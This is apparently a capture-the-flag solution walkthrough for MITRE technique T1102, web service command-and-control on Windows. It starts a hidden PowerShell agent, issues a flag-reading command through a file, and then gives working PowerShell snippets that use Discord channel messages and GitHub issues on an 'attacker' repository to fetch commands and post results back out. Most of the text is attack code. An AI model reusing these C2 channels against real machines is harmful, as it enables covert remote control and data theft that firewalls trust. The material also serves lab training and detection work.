# T1102 – Web Service C2 | Solution Walkthrough
**Difficulty:** Hard | **OS:** Windows | **MITRE:** T1102

## Background
Attackers abuse trusted web services (GitHub, Slack, Discord, Pastebin, Trello) as C2 channels.
Firewall sees: `Agent → github.com` (trusted, HTTPS, allowed) — not the actual C2 server.

## Step 1 – Start Agent
```powershell
Start-Process powershell -ArgumentList "-File C:\ProgramData\c2_agent_demo.ps1" -WindowStyle Hidden
# Agent polls every 5s
```

## Step 2 – Issue Command via "Web Service"
```powershell
Set-Content "C:\ProgramData\c2_command.txt" "type C:\Windows\System32\flag_T1102.txt"
Start-Sleep 6
Get-Content "C:\Users\Public\c2_results.txt"
# HACKTIFY{WEB_SERVICE_C2_<hostname>}
```

## Real-World Examples

### Discord Bot C2
```powershell
$token  = "Bot TOKEN_HERE"
$chanId = "CHANNEL_ID"
function Get-DiscordCmd {
    $msgs = Invoke-RestMethod -Uri "https://discord.com/api/channels/$chanId/messages" `
            -Headers @{"Authorization"="Bot $token"}
    return $msgs[0].content
}
function Send-DiscordResult($out) {
    Invoke-RestMethod -Uri "https://discord.com/api/channels/$chanId/messages" `
        -Method POST -Headers @{"Authorization"="Bot $token"} `
        -Body (@{content=$out}|ConvertTo-Json) -ContentType "application/json"
}
```

### GitHub Issues C2
```powershell
# Read command from open issue title:
$issue = Invoke-RestMethod "https://api.github.com/repos/attacker/c2-repo/issues?state=open"
$cmd   = $issue[0].title
# Post result as comment:
Invoke-RestMethod "https://api.github.com/repos/attacker/c2-repo/issues/$($issue[0].number)/comments" `
    -Method POST -Headers @{Authorization="token $PAT"} `
    -Body (@{body=$output}|ConvertTo-Json) -ContentType "application/json"
```
